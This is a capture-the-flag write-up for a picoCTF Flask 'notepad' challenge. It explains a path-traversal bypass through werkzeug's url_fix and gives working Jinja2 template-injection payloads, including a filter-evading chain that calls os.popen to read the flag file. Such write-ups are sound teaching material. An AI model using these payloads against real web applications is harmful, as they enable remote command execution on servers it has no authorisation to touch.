When you start challege you will see this picture
![alt text](../notepad/static/image.png)
Let read app.py :
![alt text](../notepad/static/image-1.png)
Default this web will render index.html attack error argument if have. But you will see this function:

      def create():
    content = request.form.get("content", "")
    if "_" in content or "/" in content:
        return redirect(url_for("index", error="bad_content"))
    if len(content) > 512:
        return redirect(url_for("index", error="long_content", len=len(content)))
    name = f"static/{url_fix(content[:128])}-{token_urlsafe(8)}.html"
    with open(name, "w") as f:
        f.write(content)
    return redirect(name)

It blacklist \_ and / character in content, length of content not over 512, if you violate either two condition, server will render index.html attact file error in /templates/error. OK but if you pass two condition , the name argument will be create with logic that it use url_fix() and take first 128 charracter of content plus token_urlsafe(8) to create new file in /static. Ok after i research about url_function i realize that it will change \ to / and i can bypass first condition.((https://tedboy.github.io/flask/_modules/werkzeug/urls.html#url_fix).)

Exploit
Let create content : ..\templates\errors\AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA{{ 7*7 }}
Server will be
![alt text](../notepad/static/image-2.png)
This is obvious because it will create the file with name have first 128 and 8 random character. But impotant it have created 1 error file with content include {{7*7}}. We can try to access with url: https://notepad.mars.picoctf.net/?error=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA-tZBIgof54dk
![alt text](../notepad/static/image-3.png)
Oke done . We can develop payload with : ..\templates\errors\AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA{{ request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('echo; cat flag*')|attr('read')() }}

?Why i choose this payload , because this payload encode \_ to \x5f and no /
Oke We go submit and give the flag
![alt text](../notepad/static/image-4.png)
